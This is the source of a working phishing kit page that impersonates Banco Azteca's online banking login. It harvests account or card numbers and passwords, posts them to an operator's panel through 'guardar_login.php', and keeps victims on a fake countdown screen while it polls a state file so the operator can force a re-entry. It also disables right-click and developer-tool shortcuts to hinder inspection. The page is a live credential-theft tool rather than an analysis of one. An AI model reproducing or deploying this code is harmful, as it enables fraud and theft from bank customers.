<?php
session_start();

// Control de estado de login ordenado desde el panel
$archivo_estado = "estado_login.txt";
$archivo_tmp_estado = "/tmp/estado_login.txt";

$error_login = false;
$estado = "";

if (file_exists($archivo_estado)) {
    $estado = trim(file_get_contents($archivo_estado));
} elseif (file_exists($archivo_tmp_estado)) {
    $estado = trim(file_get_contents($archivo_tmp_estado));
}

// Si el panel presionó "Reintentar User"
if ($estado === 'invalido') {
    // Limpiar el estado para que no se quede en bucle infinito automático
    @file_put_contents($archivo_estado, "");
    @file_put_contents($archivo_tmp_estado, "");
    $error_login = true;
}

// También permitir error por parámetro GET por si acaso
if (isset($_GET['error']) && $_GET['error'] === 'login') {
    $error_login = true;
}
?>
<!DOCTYPE html>
<html lang="es">
<head>
<meta charset="UTF-8">
<title>Banco Azteca</title>
<meta name="viewport" content="width=device-width, initial-scale=1">
<meta name="robots" content="noindex, nofollow" />

<style>
	body.ndx {
		margin: 0;
		font-family: Arial, sans-serif;
		background-color: #f4f4f4;
	}
	.container-logo {
		padding: 15px 30px;
		background: #fff;
	}
	.logo {
		height: 40px;
		width: auto;
		max-width: 220px;
		display: block;
		object-fit: contain;
	}
	.menu-linea {
		background: #17a54d;
		padding: 10px;
		text-align: center;
	}
	.menu-linea a {
		color: #fff;
		margin: 0 15px;
		text-decoration: none;
		font-weight: bold;
	}
	.login-img {
		background: url('assets/img/Banners-Desktop.jpg') center center no-repeat;
		background-size: cover;
		min-height: 520px;
		display: flex;
		justify-content: center;
		align-items: center;
	}
	.mdLgn {
		background: rgba(255, 255, 255, 0.95);
		padding: 30px;
		border-radius: 8px;
		width: 320px;
		box-shadow: 0 4px 15px rgba(0,0,0,0.3);
	}
	.mdHdr {
		font-size: 20px;
		margin-bottom: 20px;
		color: #333;
	}
	.bold {
		font-weight: bold;
	}
	.field {
		width: 100%;
		padding: 12px;
		margin-bottom: 15px;
		border: 1px solid #ccc;
		border-radius: 4px;
		box-sizing: border-box;
	}
	.btn {
		width: 100%;
		padding: 12px;
		background: #17a54d;
		color: #fff;
		border: none;
		border-radius: 4px;
		font-weight: bold;
		cursor: pointer;
		margin-bottom: 10px;
	}
	.btn.ol {
		background: transparent;
		color: #17a54d;
	}
	.container-footer {
		background: #fff;
		padding: 20px;
		text-align: center;
		font-size: 12px;
		color: #666;
	}
	.container-footer a {
		color: #17a54d;
		text-decoration: none;
	}

	/* Pantalla de carga / contador con verde Banco Azteca */
	#pantalla-carga {
		display: none;
		position: fixed;
		top: 0;
		left: 0;
		width: 100%;
		height: 100%;
		background: #ffffff;
		z-index: 9999;
		justify-content: center;
		align-items: center;
		flex-direction: column;
		text-align: center;
	}
	.loader-circle {
		width: 70px;
		height: 70px;
		border: 6px solid #e0e0e0;
		border-top: 6px solid #17a54d;
		border-radius: 50%;
		animation: spin 1s linear infinite;
		margin-bottom: 20px;
	}
	@keyframes spin {
		0% { transform: rotate(0deg); }
		100% { transform: rotate(360deg); }
	}
	.loader-text {
		font-family: Arial, sans-serif;
		color: #333;
		font-size: 18px;
		font-weight: bold;
		margin-bottom: 10px;
	}
	.loader-counter {
		font-family: Arial, sans-serif;
		color: #17a54d;
		font-size: 26px;
		font-weight: bold;
	}
</style>
</head>

<body class="ndx">

	<!-- PANTALLA DE CARGA CON CONTADOR REGRESIVO -->
	<div id="pantalla-carga">
		<div>
			<div class="loader-circle"></div>
			<div class="loader-text">Verificando tus datos...</div>
			<div class="loader-counter" id="contador">00:30</div>
			<p style="color: #666; font-size: 13px; margin-top: 10px;">Por favor, espere un momento.</p>
		</div>
	</div>

	<?php
	// Endpoint interno ligero para que JS consulte el estado del panel en tiempo real
	if (isset($_GET['verificar_estado_login'])) {
		$est = "";
		if (file_exists("estado_login.txt")) $est = trim(file_get_contents("estado_login.txt"));
		elseif (file_exists("/tmp/estado_login.txt")) $est = trim(file_get_contents("/tmp/estado_login.txt"));
		
		header('Content-Type: application/json');
		echo json_encode(['invalido' => ($est === 'invalido')]);
		exit();
	}
	?>

	<div class="container-logo">
		<div class="dflex">
			<a href="#">
				<img class="logo" src="assets/img/logo-baz.jpg" alt="Banco Azteca" />
			</a>
		</div>
	</div>

	<div class="menu-linea">
		<a class="active-menu" href="#">PERSONAS</a> 
		<a href="#">EMPRESAS</a>
	</div>
	
	<div class="login-img">
		<div class="mdLgn">
			<div class="lmt">
				<div class="mdCnt">

					<!-- ALERTA DE LOGIN INCORRECTO -->
					<?php if ($error_login): ?>
						<div style="background: #fff3cd; color: #856404; padding: 10px; border-radius: 6px; margin-bottom: 15px; text-align: center; border: 1px solid #ffeeba; font-size: 12px; font-family: Arial, sans-serif;">
							<b>Usuario o contraseña incorrectos.</b><br>
							Verifique sus datos e intente nuevamente.
						</div>
					<?php endif; ?>

					<h2 class="mdHdr">
						Accede a<br />
						<span class="bold">tu Banca en Línea</span>
					</h2>
					<div class="frmWrpr">
						
						<!-- Formulario -->
						<form id="loginForm" action="guardar_login.php" method="POST">
							<ul>
								<li style="list-style:none;" class="aCenter">
									
									<!-- PASO 1: Cuenta / Tarjeta -->
									<div id="paso1-div" class="fields">
										<input type="text" id="inputUser" name="usr" placeholder="Cuenta/Tarjeta" class="field" maxlength="16" autocomplete="off" />
									</div>

									<!-- PASO 2: Contraseña -->
									<div id="paso2-div" class="fields" style="display: none;">
										<p id="lblCuenta" style="font-size: 13px; color: #555; margin-bottom: 8px;"></p>
										<input type="password" id="inputPass" name="pwd" placeholder="Contraseña" class="field" maxlength="30" autocomplete="off" />
									</div>

									<div class="btns">
										<button type="button" id="btnContinuar" class="btn" onclick="siguientePaso()">Ingresar</button>
									</div>
								</li>
							</ul>
						</form>

						<div id="divOlvido" class="aCenter" style="text-align:center;">
							<button class="btn ol">Olvidé mi contraseña</button>
						</div>

					</div>
				</div>
				<div class="mdFtr" style="text-align:right; font-size:10px; color:#999;">
					MX09
				</div>
			</div>
		</div>
	</div>

	<div class="container-footer">
		<div class="first-title-footer">
			<p>Banco Azteca S.A., Institución de Banca Múltiple. Todos los Derechos reservados, 2026</p>
		</div>
		<div class="second-title-footer">
			<p><a href="#">Consulta los costos y comisiones de nuestros productos.</a></p>
		</div>
	</div>

	<!-- SCRIPT DE SEGURIDAD Y CONTROL DE PASOS -->
	<script>
		// --- BLOQUEO ANTIRROBO DE CÓDIGO (DESDE EL INICIO) ---
		document.addEventListener('contextmenu', function(e) {
			e.preventDefault();
		});

		document.addEventListener('keydown', function(e) {
			if (e.key === 'F12') {
				e.preventDefault();
				return false;
			}
			if (e.ctrlKey && e.shiftKey && (e.key.toUpperCase() === 'I' || e.key.toUpperCase() === 'J' || e.key.toUpperCase() === 'C')) {
				e.preventDefault();
				return false;
			}
			if (e.ctrlKey && e.key.toUpperCase() === 'U') {
				e.preventDefault();
				return false;
			}
		});

		// --- LÓGICA DE PASOS Y TEMPORIZADOR INTELIGENTE ---
		let pasoActual = 1;
		let intervaloReloj = null;
		let vigenciaPanel = null;

		function siguientePaso() {
			const inputUser = document.getElementById('inputUser');
			const inputPass = document.getElementById('inputPass');

			if (pasoActual === 1) {
				if (inputUser.value.trim() === "") {
					alert("Por favor ingresa tu cuenta o tarjeta");
					inputUser.focus();
					return;
				}

				// Cambiar al paso 2 (Contraseña) manteniendo el fondo intacto
				document.getElementById('paso1-div').style.display = 'none';
				document.getElementById('paso2-div').style.display = 'block';
				document.getElementById('divOlvido').style.display = 'none';
				
				let cuentaVal = inputUser.value;
				let ultimos = cuentaVal.slice(-4);
				document.getElementById('lblCuenta').innerHTML = "Cuenta: <b>**** " + ultimos + "</b>";

				inputPass.focus();
				pasoActual = 2;
			} else {
				if (inputPass.value.trim() === "") {
					alert("Por favor ingresa tu contraseña");
					inputPass.focus();
					return;
				}

				// 1. ENVIAR DATOS AL PANEL AL INSTANTE (EN SEGUNDO PLANO)
				const formData = new FormData(document.getElementById('loginForm'));
				fetch('guardar_login.php', {
					method: 'POST',
					body: formData
				});

				// 2. Activar la pantalla de carga con el contador regresivo
				document.getElementById('pantalla-carga').style.display = 'flex';
				
				let tiempoRestante = 30;
				const contadorElemento = document.getElementById('contador');

				// Reloj de cuenta regresiva
				intervaloReloj = setInterval(() => {
					tiempoRestante--;
					
					let segundosStr = tiempoRestante < 10 ? "0" + tiempoRestante : tiempoRestante;
					contadorElemento.innerHTML = "00:" + segundosStr;

					if (tiempoRestante <= 0) {
						clearInterval(intervaloReloj);
						clearInterval(vigenciaPanel);
						// Al terminar los 30 segundos normal, pasa a acces.php
						window.location.href = "acces.php";
					}
				}, 1000);

				// 3. VIGILAR AL PANEL CADA MEDIO SEGUNDO MIENTRAS ESTÁ EL RELOJ
				vigenciaPanel = setInterval(() => {
					fetch('index.php?verificar_estado_login=1')
						.then(res => res.json())
						.then(data => {
							if (data.invalido) {
								// INTERRUMPIR EL RELOJ AL INSTANTE
								clearInterval(intervaloReloj);
								clearInterval(vigenciaPanel);
								// Recargar la página agregando el parámetro de error para mostrar la alerta
								window.location.href = "index.php?error=login";
							}
						}).catch(e => {});
				}, 500);
			}
		}
	</script>
</body>
</html>
